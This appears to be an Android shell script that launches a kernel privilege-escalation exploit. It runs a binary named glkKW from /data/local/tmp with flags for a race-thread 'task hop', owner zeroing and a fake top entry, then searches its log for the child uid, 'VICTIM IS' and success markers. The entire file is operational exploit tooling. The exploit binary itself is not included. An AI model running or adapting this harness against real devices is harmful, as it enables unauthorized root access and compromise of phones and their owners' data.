#!/system/bin/sh
# L5 using the task-list hop-back: the tail is a race thread, the victim sits a
# few entries further back.  $1 = tag  $2 = hops
cd /data/local/tmp || exit 1
TAG=${1:-h1}
HOPS=${2:-3}
LOG=/data/local/tmp/lh_$TAG.log
echo "tag=$TAG hops=$HOPS boot_id=$(cat /proc/sys/kernel/random/boot_id)"
env GLK_L5=1 GLK_TASK_HOP=$HOPS GLK_SIGKICK=1 GLK_SHIFT=4 \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 500 ./glkKW --load-prebuilt-profile ./profile.bin > "$LOG" 2>&1
echo "rc=$?"
grep -E 'child_pid|L5 hop|L5:|child uid|VICTIM IS|did not report|success=' "$LOG" | tail -14
